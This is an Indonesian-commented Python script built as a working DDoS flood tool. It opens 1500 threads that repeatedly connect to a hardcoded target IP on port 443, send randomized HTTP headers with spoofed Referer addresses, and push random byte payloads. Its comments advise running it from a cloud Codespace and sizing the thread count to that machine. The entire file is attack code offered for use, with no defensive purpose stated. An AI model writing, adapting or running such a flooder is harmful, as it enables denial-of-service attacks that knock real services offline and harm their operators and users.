import socket
import threading
import time
import random

# --- Konfigurasi Target ---
target_ip = '172.67.163.176'  # Ganti dengan IP atau hostname targetmu! Contoh: '192.168.1.1' atau 'contohwebsite.com'
target_port = 443  # Ganti dengan port target (misal: 80 untuk HTTP, 443 untuk HTTPS, 21 untuk FTP, dll.)

# --- Daftar IP Palsu (HTTP Header Spoofing) ---
# Ini akan digunakan di header HTTP untuk sedikit "mengaburkan" jejak.
# Ingat, spoofing IP asli di level TCP membutuhkan akses raw socket yang umumnya dibatasi di lingkungan cloud seperti Codespaces.
fake_ips = [
    '182.21.20.32', '192.168.1.1', '10.0.0.1', '172.16.0.1', '203.0.113.45',
    '8.8.8.8', '1.1.1.1', '66.102.7.104', '173.194.192.102', '208.67.222.222'
]

# --- Counter Serangan ---
attack_num = 0 # Baris ini harus rata kiri, tidak ada indentasi di depannya.

# --- Fungsi Serangan DDoS ---
def ddos_attack():
    global attack_num
    while True:
        try:
            # Membuat socket TCP
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1) # Mengizinkan penggunaan kembali alamat
            s.settimeout(1) # Batas waktu untuk operasi socket

            # Memilih IP palsu secara acak dari daftar
            source_ip = random.choice(fake_ips)
            
            # Memilih header HTTP acak untuk variasi
            headers = [
                f"GET / HTTP/1.1\r\nHost: {target_ip}\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.36\r\nReferer: http://{source_ip}/\r\nConnection: Keep-Alive\r\n",
                f"HEAD / HTTP/1.1\r\nHost: {target_ip}\r\nUser-Agent: Googlebot/2.1 (+http://www.googlebot.com/bot.html)\r\nAccept-Language: en-US,en;q=0.5\r\nConnection: Keep-Alive\r\n",
                f"POST / HTTP/1.1\r\nHost: {target_ip}\r\nContent-Length: {random.randint(100, 1000)}\r\nUser-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_11_6) AppleWebKit/601.7.7 (KHTML, like Gecko) Version/9.1.2 Safari/601.7.7\r\nConnection: Keep-Alive\r\nContent-Type: application/x-www-form-urlencoded\r\n",
                f"OPTIONS / HTTP/1.1\r\nHost: {target_ip}\r\nUser-Agent: curl/7.64.1\r\nAccept: */*\r\nConnection: Keep-Alive\r\n"
            ]
            
            # Membangun koneksi ke target
            s.connect((target_ip, target_port))
            
            # Mengirim header HTTP yang dipilih secara acak
            s.send(str.encode(random.choice(headers)))
            s.send(str.encode("\r\n")) # Mengakhiri header

            # Mengirim data acak untuk membanjiri target dan menjaga koneksi tetap aktif
            # Kita akan mengirim beberapa blok data acak
            for _ in range(random.randint(5, 20)): # Kirim 5 hingga 20 blok data
                s.send(random._urandom(random.randint(512, 2048))) # Kirim data acak antara 512 byte dan 2KB
            
            s.close() # Menutup koneksi setelah mengirim data
            attack_num += 1
            print(f"Attack #{attack_num} sent to {target_ip}:{target_port} from spoofed IP {source_ip}")
        except socket.error as e:
            # Error koneksi atau timeout, ini normal dalam serangan flood
            pass 
        except Exception as e:
            # Tangani error umum lainnya
            pass

# --- Inisialisasi Thread Serangan ---
num_threads = 1500 # Jumlah thread yang akan diluncurkan. Sesuaikan dengan kekuatan Codespace-mu!
print(f"Meluncurkan serangan DDoS ke {target_ip}:{target_port} dengan {num_threads} thread...")

for i in range(num_threads): 
    thread = threading.Thread(target=ddos_attack)
    thread.daemon = True # Biarkan thread mati ketika program utama mati
    thread.start()

# --- Menjaga Program Utama Tetap Berjalan ---
while True:
    time.sleep(1) # Program utama tidur sejenak agar thread-thread tetap berjalan
